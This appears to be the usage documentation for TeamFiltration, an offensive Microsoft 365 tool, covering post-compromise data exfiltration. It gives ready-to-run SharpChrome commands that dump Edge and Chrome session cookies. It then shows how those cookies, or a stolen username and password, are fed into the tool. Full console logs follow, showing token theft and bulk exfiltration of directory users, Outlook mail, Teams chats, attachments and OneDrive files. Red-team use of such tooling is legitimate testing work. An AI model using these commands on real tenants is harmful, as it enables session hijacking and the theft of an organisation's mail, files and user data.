## Cookies
Post-Compromise, TeamFiltration can parse and utilize exported cookies in order to exfiltrate data from a targets tenant. Example using SharpChrome. 

```
Dumping Edge cookies on disk:
.\SharpChrome.exe cookies /browser:edge /format:json /setneverexpire  /quiet /consoleoutfile:SharpDump_Cookies.json

Dumping Chrome cookies on disk(Default):
.\SharpChrome.exe cookies /format:json /setneverexpire  /quiet /consoleoutfile:SharpDump_Cookies.json

Dumping Chrome cookies stdout:
.\SharpChrome.exe cookies /format:json /setneverexpire
```

Then feed that back into TeamFiltration like this
```
[♥] TeamFiltration V3.5.1 PUBLIC, created by @Flangvik at @TrustedSec
[+] Args parsed --config C:\config.txt --outpath C:\TeamFiltration --exfil --all --cookie-dump C:\SharpDump_Cookies.json
[!] The exfiltration modules does not use FireProx, ORIGIN IP WILL BE LOGGED, are you an adult? (Y/N)
[+] Reading cookie dump file
[+] Parsed token for user: dave@example.com valid for resource https://api.spaces.skype.com
[+] Successfully retrieved an access token for User:dave@example.com Resource:https://example.sharepoint.com/ using Single-Sign-On
[+] Successfully retrieved an access token for User:dave@example.com Resource:https://example-my.sharepoint.com/ using Single-Sign-On
[+] Successfully retrieved an access token for User:dave@example.com Resource:https://outlook.office365.com/ using Single-Sign-On
[+] Successfully retrieved an access token for User:dave@example.com Resource:https://graph.microsoft.com/ using Single-Sign-On
[+] Successfully retrieved an access token for User:dave@example.com Resource:https://graph.windows.net/ using Single-Sign-On
[EXFIL] 01.03.2023 14:10:38 EST Exfiltrating AAD users and groups via MS AD Graph API
[EXFIL] 01.03.2023 14:10:44 EST Exfiltrating AAD users and groups via MS graph API
[EXFIL] 01.03.2023 14:10:45 EST Got 1337 AAD users, appending to database as valid users!
[EXFIL] 01.03.2023 14:10:49 EST Exfiltrating emails from Outlook!
[EXFIL] 01.03.2023 14:10:50 EST Fetched 1337 email ID's , exfiltrating content!
[EXFIL] 01.03.2023 14:10:54 EST Exfiltrating recently used contacts
[EXFIL] 01.03.2023 14:10:55 EST Exfiltrating all sent attachments from chat logs
[EXFIL] 01.03.2023 14:10:57 EST Exfiltrating all chat logs/conversations
[EXFIL] 01.03.2023 14:10:57 EST Exfiltrating shared files from OneDrive
[EXFIL] 01.03.2023 14:10:58 EST Exfiltrating the entire personal OneDrive
[EXFIL] 01.03.2023 14:11:00 EST |--> Desktop (Folder)
[EXFIL] 01.03.2023 14:11:00 EST |--> Documents (Folder)
[EXFIL] 01.03.2023 14:11:00 EST |--> Pictures (Folder)
[EXFIL] 01.03.2023 14:11:01 EST   |--> Microsoft Teams.lnk
[EXFIL] 01.03.2023 14:11:08 EST Exfiltrating 0 recent files accessible by user
```

## Credentials
If you have credentials and simply want to use the Exfiltration portion of TeamFiltration, they can be supplied directly

```
[♥] TeamFiltration VX.X.X PUBLIC, created by @Flangvik at @TrustedSec
[+] Args parsed --config C:\config.txt --outpath C:\TeamFiltration --exfil --all --username dave@example.com --password Passw0rd123!

[!] The exfiltration modules does not use FireProx, ORIGIN IP WILL BE LOGGED, are you an adult? (Y/N)
[SPRAY] 01.03.2023 14:02:11 EST Sprayed dave@example.com:Passw0rd123!     => VALID NO MFA!
[SPRAY] 01.03.2023 14:02:19 EST Refreshed a token for => https://graph.microsoft.com
[SPRAY] 01.03.2023 14:02:29 EST Refreshed a token for => https://api.spaces.skype.com
[EXFIL] 01.03.2023 14:02:37 EST Cross-resource-refresh allowed, we can exfil all that things!
[SPRAY] 01.03.2023 14:02:40 EST Refreshed a token for => https://graph.windows.net
[SPRAY] 01.03.2023 14:02:46 EST Found valid access token in database for => https://graph.microsoft.com
[EXFIL] 01.03.2023 14:02:46 EST Exfiltrating AAD users and groups via MS graph API
[EXFIL] 01.03.2023 14:02:47 EST Got 1337 AAD users, appending to database as valid users!
[EXFIL] 01.03.2023 14:02:50 EST Exfiltrating AAD users and groups via MS AD Graph API
[SPRAY] 01.03.2023 14:04:05 EST Refreshed a token for => https://outlook.office365.com
[EXFIL] 01.03.2023 14:04:07 EST Exfiltrating emails from Outlook!
[EXFIL] 01.03.2023 14:04:08 EST Fetched 1337 email ID's , exfiltrating content!
[SPRAY] 01.03.2023 14:04:13 EST Found valid access token in database for => https://api.spaces.skype.com
[SPRAY] 01.03.2023 14:04:14 EST Refreshed a token for => https://example-my.sharepoint.com
[EXFIL] 01.03.2023 14:04:14 EST Exfiltrating recently used contacts
[EXFIL] 01.03.2023 14:04:16 EST Exfiltrating all sent attachments from chat logs
[EXFIL] 01.03.2023 14:04:17 EST Exfiltrating all chat logs/conversations
[SPRAY] 01.03.2023 14:04:26 EST Refreshed a token for => https://example.sharepoint.com
[SPRAY] 01.03.2023 14:04:26 EST Found valid access token in database for => https://example.sharepoint.com
[SPRAY] 01.03.2023 14:04:26 EST Found valid access token in database for => https://outlook.office365.com
[SPRAY] 01.03.2023 14:04:27 EST Refreshed a token for => https://management.core.windows.net
[SPRAY] 01.03.2023 14:04:27 EST Found valid access token in database for => https://graph.microsoft.com
[SPRAY] 01.03.2023 14:04:27 EST Found valid access token in database for => https://graph.windows.net
[EXFIL] 01.03.2023 14:04:32 EST Exfiltrating shared files from OneDrive
[EXFIL] 01.03.2023 14:04:34 EST Exfiltrating the entire personal OneDrive
[EXFIL] 01.03.2023 14:04:36 EST |--> Desktop (Folder)
[EXFIL] 01.03.2023 14:04:36 EST |--> Documents (Folder)
[EXFIL] 01.03.2023 14:04:36 EST |--> Pictures (Folder)
[EXFIL] 01.03.2023 14:04:37 EST   |--> Microsoft Teams.lnk
[EXFIL] 01.03.2023 14:04:40 EST Exfiltrating 0 recent files accessible by user
```